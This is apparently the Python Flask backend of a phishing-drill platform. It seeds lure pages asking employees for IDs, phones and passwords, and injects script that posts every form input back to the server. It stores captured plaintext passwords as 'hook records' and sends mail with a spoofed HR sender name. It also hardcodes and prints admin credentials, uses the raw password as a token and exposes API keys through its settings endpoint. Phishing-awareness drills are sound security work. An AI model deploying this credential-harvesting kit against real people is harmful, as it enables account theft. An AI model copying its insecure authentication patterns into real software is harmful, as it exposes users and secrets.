# -*- coding: utf-8 -*-
"""ApolloFish 安全风险演练平台（仿版）—— 单文件 Flask 后端"""
import json, os, re, time, uuid, threading
from datetime import datetime
from flask import Flask, request, jsonify, send_from_directory, g

BASE_DIR = os.path.dirname(os.path.abspath(__file__))
DATA_DIR = os.path.join(BASE_DIR, "data")
WEB_DIR = os.path.join(BASE_DIR, "web")
os.makedirs(DATA_DIR, exist_ok=True)

app = Flask(__name__, static_folder=None)
app.secret_key = "apollofish-demo-secret"

DB_PATH = os.path.join(DATA_DIR, "db.json")
_LOCK = threading.RLock()

# ---------------- 数据存取 ----------------
DEFAULT_DB = {
    "settings": {
        "username": "admin",
        "password": "admin123",
        "model_settings": {
            "timeout": 300, "retries": 2, "default_vendor": "DeepSeek 深搜",
            "default_model": "deepseek-chat",
            "vendors": [
                {"name": "DeepSeek 深搜", "enabled": True, "key": "sk-xxxx-demo", "models": ["deepseek-chat", "deepseek-reasoner"]},
                {"name": "阿里云", "enabled": True, "key": "sk-xxxx-ali", "models": ["qwen-turbo"]},
                {"name": "英伟达", "enabled": False, "key": "", "models": ["z-ai/glm-4.7"]},
            ],
        },
    },
    "web_templates": [],
    "sites": [],
    "mail_templates": [],
    "mail_tasks": [],
    "hook_records": [],
    "push_logs": [],
}

SAMPLE_TPL = '''<!DOCTYPE html>
<html>
<head>
<meta charset="UTF-8">
<title>信息登记</title>
<style>
.input-container{max-width:400px;margin:80px auto;padding:30px;background:#fff;border-radius:10px;box-shadow:0 2px 10px rgba(0,0,0,.1);font-family:"Microsoft YaHei",sans-serif}
input{width:100%;padding:12px;margin:8px 0;border:1px solid #e0e0e0;border-radius:6px;box-sizing:border-box}
input[type=button]{background-color:#4a90e2;color:#fff;border:none;cursor:pointer;font-weight:bold}
</style>
</head>
<body style="background-color:#f5f5f5">
<div class="input-container">
<h3 style="text-align:center">2026年高温津贴申请表</h3>
姓名：<input type="text" name="username"><br>
工号：<input type="text" name="employee_id"><br>
手机号：<input type="text" name="phone"><br>
密码(验证)：<input type="password" name="userpwd"><br>
<input type="button" onclick="login()" value="提交">
</div>
</body>
</html>'''

def _tpl_html(title, fields, btn="提交"):
    rows = "".join('%s：<input type="%s" name="%s"><br>' % (label, typ, name) for label, name, typ in fields)
    return '''<!DOCTYPE html><html><head><meta charset="UTF-8"><title>%s</title>
<style>.c{max-width:400px;margin:80px auto;padding:30px;background:#fff;border-radius:10px;box-shadow:0 2px 10px rgba(0,0,0,.1);font-family:"Microsoft YaHei"}
input{width:100%%;padding:12px;margin:8px 0;border:1px solid #e0e0e0;border-radius:6px;box-sizing:border-box}
input[type=button]{background-color:#4a90e2;color:#fff;border:none;cursor:pointer;font-weight:bold}</style></head>
<body style="background:#f5f5f5"><div class="c"><h3 style="text-align:center">%s</h3>%s
<input type="button" onclick="login()" value="%s"></div></body></html>''' % (title, title, rows, btn)

def seed():
    d = load_db()
    if d["web_templates"]:
        return
    # ---------- 网页模板（4个） ----------
    t1 = new_id()
    d["web_templates"].insert(0, {
        "id": t1, "type": "高温补贴", "name": "2026年高温津贴申请表",
        "desc": "模拟企业高温津贴登记",
        "content": _tpl_html("2026年高温津贴申请表", [("姓名","username","text"),("工号","employee_id","text"),("手机号","phone","text"),("密码(验证)","userpwd","password")]),
        "btn_type": "弹窗提示", "btn_content": "信息已登记，补贴将于下月发放",
        "onclick_ok": True, "ext_check": "通过", "created_at": now()})
    t2 = new_id()
    d["web_templates"].insert(0, {
        "id": t2, "type": "系统通知", "name": "账号安全问题更新通知",
        "desc": "模拟企业IT账号安全核验",
        "content": _tpl_html("账号安全问题更新通知", [("账号","account","text"),("密码","password","password"),("手机号","phone","text"),("安全答案","security_answer","text")], "立即验证"),
        "btn_type": "弹窗提示", "btn_content": "登录成功",
        "onclick_ok": True, "ext_check": "通过", "created_at": now()})
    t3 = new_id()
    d["web_templates"].insert(0, {
        "id": t3, "type": "信息登记", "name": "内部培训签到登记",
        "desc": "模拟企业安全培训签到",
        "content": _tpl_html("安全培训签到", [("姓名","username","text"),("部门","dept","text"),("邮箱","email","email")], "签到"),
        "btn_type": "跳转URL", "btn_content": "https://example.com/training-done",
        "onclick_ok": True, "ext_check": "通过", "created_at": now()})

    # ---------- 钓鱼站点（2个，都开启） ----------
    s1 = new_id()
    d["sites"].insert(0, {"id": s1, "status": "open", "template_id": t1, "template_name": "2026年高温津贴申请表",
                          "port": "8080", "domain": "", "created_at": now()})
    s2 = new_id()
    d["sites"].insert(0, {"id": s2, "status": "open", "template_id": t2, "template_name": "账号安全问题更新通知",
                          "port": "8081", "domain": "mail.polaris-demo.com", "created_at": now()})

    # ---------- 邮箱模板（2个） ----------
    d["mail_templates"].insert(0, {
        "id": new_id(), "type": "简历", "name": "医学简历投递", "subject": "个人简历-张三-北京医科大学",
        "desc": "基于医院场景的求职简历投递模板",
        "content": "尊敬的招聘老师：\n您好！\n我是北京医科大学临床医学专业毕业生张三...", "created_at": now()})
    d["mail_templates"].insert(0, {
        "id": new_id(), "type": "系统通知", "name": "邮箱容量即将满通知", "subject": "【系统通知】您的邮箱容量已达95%",
        "desc": "模拟企业邮箱容量告警",
        "content": "尊敬的用户：\n您的企业邮箱容量已使用95%，请尽快登录清理...", "created_at": now()})

    # ---------- 邮箱钓鱼任务（1个，已发送） ----------
    d["mail_tasks"].insert(0, {
        "id": new_id(), "title": "医疗行业钓鱼演习", "status": "open", "progress": "已完成",
        "success": 8, "fail": 1, "created_at": now(),
        "receivers": [{"name": "张三", "email": "zhangsan@example.com", "phone": "13800000001", "dept": "开发部"}]})

    # ---------- 上钩记录（6条，含已提交/仅打开） ----------
    samples = [
        (s1, "2026年高温津贴申请表", "Windows", "Chrome", [["username","李四"],["employee_id","A1024"],["phone","13912345678"],["userpwd","Lisi@2026"]], True, "10.8.0.21"),
        (s1, "2026年高温津贴申请表", "Windows", "Chrome", [["username","王五"],["employee_id","A1031"],["phone","13700001111"],["userpwd","Wangwu"]], True, "10.8.0.35"),
        (s2, "账号安全问题更新通知", "MacOS", "Safari", [["account","zhao@corp.com"],["password","Zhao@888"]], True, "10.8.0.48"),
        (s2, "账号安全问题更新通知", "Windows", "Edge", [], False, "10.8.0.55"),
        (s1, "2026年高温津贴申请表", "Linux", "Chrome", [], False, "10.8.0.61"),
        (s2, "账号安全问题更新通知", "Windows", "Firefox", [], False, "10.8.0.72"),
    ]
    ua_map = {
        ("Windows","Chrome"): "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        ("MacOS","Safari"): "Mozilla/5.0 (Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.0 Safari/605.1.15",
        ("Windows","Edge"): "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edg/133.0.0.0",
        ("Linux","Chrome"): "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/133.0.0.0 Safari/537.36",
        ("Windows","Firefox"): "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:134.0) Gecko/20100101 Firefox/134.0",
    }
    for i, (sid, task, os_name, br, content, submitted, ip) in enumerate(samples):
        d["hook_records"].insert(0, {
            "token": new_id(), "type": "网页钓鱼", "task": task, "task_id": sid,
            "submitted": submitted,
            "content": [{"name": n, "value": v} for n, v in content],
            "stay": [85, 210, 156, 34, 12, 48][i], "first_seen": "2026-12-06 09:%02d:12" % (10 + i * 3),
            "filled_at": "2026-12-06 09:%02d:40" % (10 + i * 3) if submitted else "",
            "last_online": "2026-12-06 10:%02d:00" % (20 + i * 4),
            "source": {"ipv4": ip, "ipv6": "-", "user_agent": ua_map[(os_name, br)]}})

    # ---------- 推送日志（6条） ----------
    logs = [
        ("success", "安全告警：李四（A1024）触发网页提交，手机 139****5678", "-"),
        ("success", "安全告警：王五（A1031）触发网页提交，手机 137****1111", "-"),
        ("success", "安全告警：赵六 触发邮件行为，邮箱 zhao****@corp.com", "-"),
        ("fail", "安全告警：钱七 触发邮件行为", "推送接口返回限流，等待下次重试"),
        ("success", "安全告警：孙八 访问了钓鱼站点但未提交", "-"),
        ("success", "安全告警：周九 访问了钓鱼站点但未提交", "-"),
    ]
    for i, (st, ct, err) in enumerate(logs):
        d["push_logs"].insert(0, {"id": i + 1, "status": st, "content": ct, "error": err})

    save_db(d)

def load_db():
    if not os.path.exists(DB_PATH):
        save_db(DEFAULT_DB)
        seed()
    with open(DB_PATH, "r", encoding="utf-8") as f:
        return json.load(f)

def save_db(db):
    with open(DB_PATH, "w", encoding="utf-8") as f:
        json.dump(db, f, ensure_ascii=False, indent=2)

def db():
    if "db" not in g:
        g.db = load_db()
    return g.db

def commit():
    with _LOCK:
        d = load_db()
        d.update(g.db)
        save_db(d)

def now():
    return datetime.now().strftime("%Y-%m-%d %H:%M:%S")

def new_id():
    return str(uuid.uuid4())

# ---------------- 认证 ----------------
@app.before_request
def auth():
    if request.path.startswith("/api/login"):
        return None
    if request.path.startswith("/pf/"):      # 钓鱼页对外，不校验后台登录
        return None
    if request.path.startswith("/static/"):
        return None
    if not request.path.startswith("/api/"):  # 页面直接返回
        return None
    token = request.headers.get("Authorization", "")
    if token != "bearer " + db()["settings"]["username"] + ":" + db()["settings"]["password"]:
        return jsonify({"ok": False, "msg": "未登录或会话过期"}), 401
    return None

@app.route("/api/login", methods=["POST"])
def api_login():
    d = request.get_json(force=True)
    s = db()["settings"]
    if d.get("username") == s["username"] and d.get("password") == s["password"]:
        return jsonify({"ok": True, "token": "bearer %s:%s" % (s["username"], s["password"])})
    return jsonify({"ok": False, "msg": "账号或密码错误"}), 401

@app.route("/api/me")
def api_me():
    return jsonify({"ok": True, "username": db()["settings"]["username"]})

# ---------------- 首页大屏统计 ----------------
@app.route("/api/dashboard")
def api_dashboard():
    d = db()
    running = [s for s in d["sites"] if s["status"] == "open"]
    open_ips, submitted = set(), set()
    os_set, br_set = {}, {}
    total_visits = len(d["hook_records"])          # 累计打开次数（不去重）
    total_submitted = sum(1 for r in d["hook_records"] if r.get("submitted"))  # 累计提交次数
    for r in d["hook_records"]:
        src = r.get("source", {})
        ua = src.get("user_agent", "")
        os_name = "Windows" if "Windows" in ua else ("MacOS" if "Mac OS" in ua else ("Linux" if "Linux" in ua else ("鸿蒙" if "Harmony" in ua else "其他")))
        br = "Edge" if "Edg" in ua else ("火狐" if "Firefox" in ua else ("谷歌" if "Chrome" in ua else ("Safari" if "Safari" in ua else ("IE" if ("MSIE" in ua or "Trident" in ua) else "其他"))))
        os_set[os_name] = os_set.get(os_name, 0) + 1
        br_set[br] = br_set.get(br, 0) + 1
        open_ips.add(src.get("ipv4", r.get("token", "")))
        if r.get("submitted"):
            submitted.add(src.get("ipv4", r.get("token", "")))
    opened = len(open_ips)
    unsub = opened - len(submitted)
    rate = (total_submitted / total_visits * 100) if total_visits else 0
    risk = max(0, 100 - int(rate))
    level = "安全" if risk >= 80 else ("注意" if risk >= 50 else "高危")
    return jsonify({"ok": True, "stats": {
        "running_tasks": len(running),
        "template_count": len(d["web_templates"]),
        "risk_score": risk, "risk_level": level,
        "opened": opened, "unsubmitted": max(unsub, 0), "submitted": len(submitted),
        "total_visits": total_visits, "total_submitted": total_submitted,
        "rate": round(rate, 1),
        "os": os_set, "browser": br_set,
        "sites": [{"id": s["id"], "name": s.get("name") or s.get("template_name", ""), "port": s["port"], "status": s["status"]} for s in d["sites"]],
    }})

# ---------------- 网页模板 ----------------
@app.route("/api/web-templates", methods=["GET", "POST"])
def web_templates():
    d = db()
    if request.method == "GET":
        return jsonify({"ok": True, "list": d["web_templates"]})
    item = request.get_json(force=True)
    item["id"] = new_id()
    item["created_at"] = now()
    item["btn_type"] = item.get("btn_type", "弹窗提示")
    item["btn_content"] = item.get("btn_content", "信息已登记")
    item["onclick_ok"] = 'onclick="login()"' in item.get("content", "")
    item["ext_check"] = "通过" if not re.search(r'(https?:)?//[^\s"\']+\.(css|js)', item.get("content", "")) else "无外链"
    d["web_templates"].insert(0, item)
    commit()
    return jsonify({"ok": True, "item": item})

@app.route("/api/web-templates/<tid>", methods=["PUT", "DELETE"])
def web_template(tid):
    d = db()
    if request.method == "DELETE":
        d["web_templates"] = [t for t in d["web_templates"] if t["id"] != tid]
        commit()
        return jsonify({"ok": True})
    item = request.get_json(force=True)
    for t in d["web_templates"]:
        if t["id"] == tid:
            t.update(item)
            t["onclick_ok"] = 'onclick="login()"' in item.get("content", t.get("content", ""))
    commit()
    return jsonify({"ok": True})

# ---------------- 网页钓鱼站点 ----------------
@app.route("/api/sites", methods=["GET", "POST"])
def sites():
    d = db()
    if request.method == "GET":
        return jsonify({"ok": True, "list": d["sites"]})
    item = request.get_json(force=True)
    item["id"] = new_id()
    tpl = next((t for t in d["web_templates"] if t["id"] == item.get("template_id")), None)
    item["template_name"] = tpl["name"] if tpl else "未关联模板"
    item["created_at"] = now()
    d["sites"].insert(0, item)
    commit()
    return jsonify({"ok": True, "item": item})

@app.route("/api/sites/<sid>", methods=["PUT", "DELETE"])
def site(sid):
    d = db()
    if request.method == "DELETE":
        d["sites"] = [s for s in d["sites"] if s["id"] != sid]
        commit()
        return jsonify({"ok": True})
    item = request.get_json(force=True)
    for s in d["sites"]:
        if s["id"] == sid:
            s.update(item)
    commit()
    return jsonify({"ok": True})

# ---------------- 邮箱模板 ----------------
@app.route("/api/mail-templates", methods=["GET", "POST"])
def mail_templates():
    d = db()
    if request.method == "GET":
        return jsonify({"ok": True, "list": d["mail_templates"]})
    item = request.get_json(force=True)
    item["id"] = new_id()
    item["created_at"] = now()
    d["mail_templates"].insert(0, item)
    commit()
    return jsonify({"ok": True, "item": item})

@app.route("/api/mail-templates/<tid>", methods=["PUT", "DELETE"])
def mail_template(tid):
    d = db()
    if request.method == "DELETE":
        d["mail_templates"] = [t for t in d["mail_templates"] if t["id"] != tid]
        commit()
        return jsonify({"ok": True})
    item = request.get_json(force=True)
    for t in d["mail_templates"]:
        if t["id"] == tid:
            t.update(item)
    commit()
    return jsonify({"ok": True})

# ---------------- 邮箱钓鱼任务 ----------------
@app.route("/api/mail-tasks", methods=["GET", "POST"])
def mail_tasks():
    d = db()
    if request.method == "GET":
        return jsonify({"ok": True, "list": d["mail_tasks"]})
    item = request.get_json(force=True)
    item["id"] = new_id()
    item["status"] = "open"
    item["progress"] = "待发送"
    item["success"] = 0
    item["fail"] = 0
    item["created_at"] = now()
    item["receivers"] = item.get("receivers", [])
    d["mail_tasks"].insert(0, item)
    commit()
    return jsonify({"ok": True, "item": item})

@app.route("/api/mail-tasks/<tid>", methods=["DELETE"])
def mail_task(tid):
    d = db()
    d["mail_tasks"] = [t for t in d["mail_tasks"] if t["id"] != tid]
    commit()
    return jsonify({"ok": True})

@app.route("/api/mail-tasks/<tid>/send", methods=["POST"])
def mail_task_send(tid):
    import smtplib
    from email.mime.text import MIMEText
    from email.header import Header
    d = db()
    for t in d["mail_tasks"]:
        if t["id"] == tid:
            receivers = t.get("receivers", [])
            smtp_host = t.get("smtp", "")
            smtp_port = int(t.get("port", 465) or 465)
            user = t.get("smtp_user", "")
            pwd = t.get("smtp_pass", "")
            subject = t.get("subject", "钓鱼演练邮件")
            body = t.get("body", "")
            mail_from = t.get("mail_from") or user
            from_name = t.get("from_name", "人事部")

            # 没填SMTP账号 → 演示模式
            if not user or not pwd or not smtp_host:
                t["progress"] = "发送中"
                n = len(receivers)
                t["success"] = n
                t["fail"] = 0
                t["progress"] = "已完成（演示模式，未真发）"
                commit()
                return jsonify({"ok": True, "item": t, "demo": True})

            # 真发模式
            t["progress"] = "发送中"
            commit()
            ok_cnt, fail_cnt = 0, 0
            errors = []
            try:
                server = smtplib.SMTP_SSL(smtp_host, smtp_port, timeout=15)
                server.login(user, pwd)
                from email.utils import formataddr
                for r in receivers:
                    to_addr = r.get("email", "")
                    if not to_addr:
                        fail_cnt += 1
                        errors.append("空收件人地址")
                        continue
                    try:
                        msg = MIMEText(body, "plain", "utf-8")
                        msg["From"] = formataddr((str(Header(from_name, "utf-8")), mail_from))
                        msg["To"] = formataddr((str(Header(r.get("name", ""), "utf-8")), to_addr))
                        msg["Subject"] = Header(subject, "utf-8")
                        server.sendmail(mail_from, [to_addr], msg.as_string())
                        ok_cnt += 1
                    except Exception as e:
                        fail_cnt += 1
                        errors.append(f"{to_addr}: {str(e)[:100]}")
                server.quit()
            except Exception as e:
                t["progress"] = "连接/登录失败：" + str(e)[:120]
                t["error"] = str(e)
                commit()
                return jsonify({"ok": False, "msg": str(e)})

            t["success"] = ok_cnt
            t["fail"] = fail_cnt
            t["errors"] = errors
            t["progress"] = "已完成（真发）" if not fail_cnt else f"完成：成功{ok_cnt}/失败{fail_cnt}"
            commit()
            return jsonify({"ok": True, "item": t, "demo": False, "errors": errors})
    return jsonify({"ok": False, "msg": "任务不存在"}), 404

# ---------------- 上钩记录 ----------------
@app.route("/api/hooks")
def hooks():
    d = db()
    return jsonify({"ok": True, "list": d["hook_records"]})

@app.route("/api/hooks/<hid>", methods=["DELETE"])
def hook(hid):
    d = db()
    d["hook_records"] = [r for r in d["hook_records"] if r["token"] != hid]
    commit()
    return jsonify({"ok": True})

@app.route("/api/push-logs")
def push_logs():
    d = db()
    return jsonify({"ok": True, "list": d["push_logs"]})

# ---------------- 系统设置 ----------------
@app.route("/api/settings", methods=["GET", "POST"])
def settings():
    d = db()
    if request.method == "POST":
        d["settings"].update(request.get_json(force=True))
        commit()
    return jsonify({"ok": True, "settings": d["settings"]})

# ---------------- 钓鱼页对外渲染 ----------------
def _find_site(tid):
    d = load_db()
    return next((s for s in d["sites"] if s["id"] == tid), None)

@app.route("/pf/<tid>")
def phish_page(tid):
    site = _find_site(tid)
    if not site:
        return "站点不存在或已下线", 404
    d = load_db()
    tpl = next((t for t in d["web_templates"] if t["id"] == site.get("template_id")), None)
    token = new_id()
    ua = request.headers.get("User-Agent", "")
    rec = {
        "token": token, "type": "网页钓鱼", "task": site.get("template_name", ""),
        "task_id": site.get("id", ""), "submitted": False, "content": [],
        "stay": 0, "first_seen": now(), "filled_at": "", "last_online": now(),
        "source": {"ipv4": request.remote_addr or "127.0.0.1", "ipv6": "-", "user_agent": ua},
    }
    d["hook_records"].insert(0, rec)
    d["push_logs"].insert(0, {"id": len(d["push_logs"]) + 1, "status": "success",
                              "content": "安全告警：有人访问了钓鱼站点 %s（%s）" % (rec["task"], token[:8]),
                              "error": "-"})
    save_db(d)
    html = tpl["content"] if tpl else "<h1>模板缺失</h1>"
    btn_type = site.get("btn_type", tpl["btn_type"] if tpl else "弹窗提示")
    btn_content = site.get("btn_content", tpl["btn_content"] if tpl else "信息已登记")
    if btn_type == "弹窗提示":
        after = "alert(%s);" % json.dumps(btn_content)
    elif btn_type == "跳转URL":
        after = "location.href=%s;" % json.dumps(btn_content)
    else:
        after = "%s;" % btn_content
    inject = """
<script>
var __t0 = Date.now();
function login(){
  var data = [];
  var inputs = document.querySelectorAll('input,select,textarea');
  for (var i=0;i<inputs.length;i++){
    data.push({name: inputs[i].name || inputs[i].type, value: inputs[i].value});
  }
  var stay = Math.round((Date.now() - __t0)/1000);
  var xhr = new XMLHttpRequest();
  xhr.open('POST','/pf/%s/report',true);
  xhr.setRequestHeader('Content-Type','application/json');
  xhr.send(JSON.stringify({token:'%s', content: data, stay: stay}));
  %s
}
</script>
""" % (tid, token, after)
    return html + inject

@app.route("/pf/<tid>/report", methods=["POST"])
def phish_report(tid):
    data = request.get_json(force=True)
    d = load_db()
    for r in d["hook_records"]:
        if r["token"] == data.get("token"):
            r["content"] = data.get("content", [])
            r["submitted"] = True
            r["filled_at"] = now()
            r["stay"] = data.get("stay", r.get("stay", 0))
    save_db(d)
    return jsonify({"ok": True})

# ---------------- 页面入口 ----------------
@app.route("/")
def index():
    return send_from_directory(WEB_DIR, "login.html")

@app.route("/admin/")
def admin():
    return send_from_directory(WEB_DIR, "index.html")

@app.route("/web/<path:fn>")
def web_static(fn):
    return send_from_directory(WEB_DIR, fn)

if __name__ == "__main__":
    print("ApolloFish 后台地址: http://127.0.0.1:5000/admin/")
    print("账号: admin  密码: admin123")
    app.run(host="0.0.0.0", port=5000, debug=False)
